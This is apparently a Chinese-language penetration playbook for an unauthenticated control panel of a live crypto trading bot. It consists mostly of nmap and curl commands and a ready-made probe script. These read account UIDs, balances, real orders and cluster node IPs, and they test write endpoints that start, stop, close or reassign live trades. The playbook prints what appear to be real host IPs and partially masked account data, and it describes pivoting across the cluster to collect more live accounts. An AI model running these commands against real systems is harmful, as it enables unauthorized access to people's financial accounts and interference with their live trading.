# HiBT 分布式交易机器人 - 主控面板（9000）全 API 零认证

## 0 前置
- 目标 9000/tcp 明文 HTTP 直连可达（无 TLS，curl 用 http://）
- 全程不需要 Cookie / Token / 账号
- 栈指纹：Flask + `Server: Werkzeug/3.1.9 Python/3.12.13`
- 定位方式：`nmap -p- --open -T4 -Pn <ip>`；面板常与宝塔/其他业务共机，只开 9000 不代表是 Web 站点，必须直连看标题

## 1 指纹判定
```bash
curl -sk --noproxy '*' -D - http://<ip>:9000/ | head -40
```
判据（两条同时满足）：
- 响应头 `Server: Werkzeug/3.1.9 Python/3.12.13`、`Content-Type: text/html; charset=utf-8`
- HTML `<title>HiBT 分布式交易机器人 - 主控面板（R2026.1105-1版 · 实盘下单 · S6 + RESO + F9）</title>`

首页为单文件内联 JS 面板，路由清单可直接从首页源码提取：
```bash
curl -sk --noproxy '*' http://<ip>:9000/ | grep -oE "'/api/[a-zA-Z0-9_/.-]+'" | sort -u
```

## 2 只读接口（无认证，回显真实业务数据）
### 2.1 账户与余额
```bash
curl -sk --noproxy '*' http://<ip>:9000/api/dashboard/account
```
命中的回显形态（关键字段）：
```json
{"account":{"level":"新手","platform":"PC","uid":"2071********1241"},
 "balance":{"amount":"0.906","coin":"usdt","frozen":"0","margin":"0","profit":"0"},
 "configured":true,
 "summary":{"available":0.906,"equity_est":0.906,"coin":"USDT"},
 "updated":"2026-11-15 00:21:49","ok":true}
```
判据：200 + `uid` 为真实交易账户号 + `balance.amount` 为真实余额 + `configured:true`。

### 2.2 实盘订单与策略账本
```bash
curl -sk --noproxy '*' http://<ip>:9000/api/dashboard/live
```
关键字段：
- `dry_run:false` —— 实盘模式（true 为演练，价值降级）
- `orders[]` —— 每笔含 `orderId`（如 CO2115669473854930944）、`symbol`、`dir_text`、`openPrice`/`closePrice`、`payout`、`result`（正/负）、`status`（已结算）、`strategy`（S6/RESO/F9）、`timeUnit`、`closeTime`
- `books.S6 / books.RESO / books.F9` —— 各策略 `n_settled / wins / losses / pnl / payout_sum`
- `coins.BTCUSDT` —— 下单参数 `payout / max / min / max_pos / payout_call / payout_put`
- `available` —— 可用余额

判据：200 + `orders` 数组非空且含真实订单号与结算盈亏，即证明读取到实盘成交明细；`configured:true` 表示数据源已接通。

### 2.3 运行状态与集群拓扑
```bash
curl -sk --noproxy '*' http://<ip>:9000/api/audit/cross
```
回显形态：
```json
{"build_consistent":true,"day":"2026-11-15",
 "diffs":[{"a":"106.53.195.127","b":"119.91.203.73","common":0,"only_a":[],"only_b":[]}, ...],
 "hosts":[{"host":"106.53.195.127","version":"R2026.1105-2","build":"be08de59","uptime":"2026-11-05 23:48:20","live":false,"halted":false,"ok_health":true,"fired":151}, ...]}
```
用途：`hosts[]` 直接给出同集群全部节点 IP，用于横向；同集群每台实例各挂一个实盘账户（本例三台分别为 2071\*\*\*\*\*\*\*\*1241 / 2069\*\*\*\*\*\*\*\*1696 / 2074\*\*\*\*\*\*\*\*1634，余额 0.906 / 114.195 / 183.551 USDT）。

### 2.4 其他可读面
按首页 JS 提取的路径逐个 GET，常见还有：`/api/dashboard/stats`、`/api/config`（策略/风控参数与数据源地址，本例配置内出现数据源域名 `api-ws.taichuwuji.com`）、`/api/health`、`/api/logs`。

## 3 写接口验证（零副作用，只证明可达，不发合法指令）
### 3.1 控制接口
```bash
curl -sk --noproxy '*' -X POST -H 'Content-Type: application/json' \
  -d '{"action":"__artex_probe__"}' http://<ip>:9000/api/dashboard/live/control
```
回显：
```json
{"error":"未知指令 __artex_probe__","ok":false}
```
判据：HTTP 200 + 服务器把 action 送进业务分发器并回显「未知指令」。返回 401/403 或登录页 = 该实例有鉴权，另找入口。
合法 action（从首页 JS 的 control 调用处提取，常见 start/stop/close_all/assign 语义）会直接作用于实盘机器人；取证只用非法 action，不触发真实下单/平仓。

### 3.2 订单赋值接口
```bash
curl -sk --noproxy '*' -X POST -H 'Content-Type: application/json' \
  -d '{"orderId":"__artex_probe__","strategy":"S6"}' http://<ip>:9000/api/dashboard/live/assign
```
回显：
```json
{"ok":true,"orderId":"__artex_probe__","strategy":"S6"}
```
判据：对不存在的订单号直接 `ok:true` —— 无归属校验、无存在性校验、无认证。证明任意人可向实盘机器人提交订单/策略绑定。

### 3.3 状态变更接口
`POST /api/dashboard/reset`、`POST /api/dashboard/prune` 同属无认证写面，先读首页 JS 确认路径，再用非法/空参数探（避免真删统计数据）。

## 4 一键复验脚本
```bash
#!/usr/bin/env bash
# hibt_probe.sh <ip> [port]
IP=${1:?ip}; PORT=${2:-9000}; B="http://$IP:$PORT"
C="curl -sk --noproxy '*' -m 8"
echo "[*] title:"; $C "$B/" | grep -o '<title>.*</title>'
echo "[*] account:"; $C "$B/api/dashboard/account"
echo "[*] live:";    $C "$B/api/dashboard/live" | head -c 800; echo
echo "[*] audit/cross:"; $C "$B/api/audit/cross" | head -c 800; echo
echo "[*] control:"; $C -X POST -H 'Content-Type: application/json' -d '{"action":"__artex_probe__"}' "$B/api/dashboard/live/control"; echo
echo "[*] assign:";  $C -X POST -H 'Content-Type: application/json' -d '{"orderId":"__artex_probe__","strategy":"S6"}' "$B/api/dashboard/live/assign"; echo
```
判定为成立的最低证据集：`account` 200 且含真实 uid+balance，`live` 200 且 `dry_run:false` 或 orders 非空，`control` 回显业务错误字符串。

## 5 常见失败原因
1. 本机有 HTTP 代理，`curl` 走代理连不上 9000 明文端口 → 全部请求加 `--noproxy '*'`。
2. 只扫 80/443 → 面板在 9000，先 `nmap -p-` 全端口。
3. 只看到根路径 200 就下结论 → 必须抓 `/api/dashboard/account` 的 JSON，含 uid/balance 才算未授权读取，SPA 壳页 200 不算。
4. 目标为演练模式 → `dry_run:true` 时订单为模拟盘，价值降级，报告里要标注。
5. 版本不同 action 名称不同 → 从首页内联 JS 里 `grep -oE "'/api/[^']+'"` 取真实路由与 action 枚举，别照抄本文路径。
6. HTTPS 访问返回 400/乱码 → 面板是明文 HTTP，用 `http://` 而非 `https://`。
7. assign 返回 ok:true 只证明写接口无鉴权；要证明能改实盘状态需合法 action，取证阶段停在业务逻辑可达即止。

## 6 影响面定级依据
- 数据面：实盘账户 UID、USDT 余额、40+ 笔真实订单（订单号/开平仓价/盈亏/结算结果）、策略账本 S6+RESO+F9、风控与下单参数、健康度、集群节点 IP
- 控制面：`/api/dashboard/live/control`（启动/停止/平仓语义）、`/api/dashboard/live/assign`（任意订单绑定）、`/reset`、`/prune`
- 横向面：`/api/audit/cross` 直接列出同集群全部节点，逐台复验即可批量拿到多个实盘账户